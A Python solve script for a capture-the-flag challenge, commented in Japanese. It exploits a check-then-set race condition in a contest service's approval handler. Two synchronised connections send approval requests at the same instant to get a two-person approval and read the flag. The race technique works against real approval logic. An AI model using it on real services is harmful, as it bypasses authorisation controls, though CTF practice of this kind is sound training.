#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
misc/c16 「刹那の偽証」 solve

脆弱性: REQUEST ハンドラの TOCTOU 競合。
    pool.discard(nonce)          # nonce 消費
    if not s["used"]:            # 申請枠チェック
        time.sleep(APPROVAL_DELAY)  # 0.1s(ロック無し)
        s["used"] = True         # ← ここまでチェックとセットの間が空く
        s["approvals"].add(approver)
申請枠チェックとセットの間が排他されていないので、必要二名ぶんの REQUEST を
0.1s の窓の中で同時に撃つと、両方が used=False を読んでから両方承認を記録する。
→ OPEN で二名承認成立 → flag。

接続先: misc-02.ctfd.contest 30002 (scope.txt にあり)
"""
import socket
import threading
import time
import re

HOST = "misc-02.ctfd.contest"
PORT = 30002


def recvall(sock, timeout=3.0):
    sock.settimeout(timeout)
    buf = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
            # 行プロトコル。少し待って追加が来なければ抜ける
            sock.settimeout(0.4)
    except socket.timeout:
        pass
    return buf.decode("utf-8", errors="replace")


def cmd(sock, line, timeout=3.0):
    sock.sendall((line + "\n").encode())
    return recvall(sock, timeout)


def main():
    # --- 準備: 1本の接続で START / STATUS / CHALLENGE ---
    c0 = socket.create_connection((HOST, PORT), timeout=10)
    banner = recvall(c0)
    print("[banner]\n" + banner)

    out = cmd(c0, "START")
    print("[START]\n" + out)
    m = re.search(r"セッショントークン:\s*([0-9a-f]+)", out)
    token = m.group(1)
    print("[token]", token)

    out = cmd(c0, f"STATUS {token}")
    print("[STATUS]\n" + out)
    m = re.search(r"必要な二名:\s*([a-z]+),\s*([a-z]+)", out)
    a, b = m.group(1), m.group(2)
    print("[required]", a, b)

    out = cmd(c0, f"CHALLENGE {token} {a}")
    na = re.search(r"承認鍵\(nonce\):\s*([0-9a-f]+)", out).group(1)
    out = cmd(c0, f"CHALLENGE {token} {b}")
    nb = re.search(r"承認鍵\(nonce\):\s*([0-9a-f]+)", out).group(1)
    print("[nonces]", a, na, "/", b, nb)

    # --- 競合: 2本の接続で REQUEST を同時に撃つ ---
    barrier = threading.Barrier(2)
    results = {}

    def fire(name, approver, nonce):
        s = socket.create_connection((HOST, PORT), timeout=10)
        recvall(s, 1.0)  # banner 読み捨て
        line = f"REQUEST {token} {approver} {nonce}\n".encode()
        barrier.wait()            # 2本そろうまで待つ
        s.sendall(line)           # 同時送信
        results[name] = recvall(s, 3.0)
        s.close()

    t1 = threading.Thread(target=fire, args=("A", a, na))
    t2 = threading.Thread(target=fire, args=("B", b, nb))
    t1.start(); t2.start()
    t1.join(); t2.join()
    print("[REQUEST A]\n" + results["A"])
    print("[REQUEST B]\n" + results["B"])

    # --- OPEN ---
    out = cmd(c0, f"OPEN {token}")
    print("[OPEN]\n" + out)
    c0.close()

    m = re.search(r"FLAG\{[^}]*\}", out)
    if m:
        print("\n[*] FLAG:", m.group(0))
        return m.group(0)
    print("\n[!] flag not found; race may have lost. retry.")
    return None


if __name__ == "__main__":
    main()
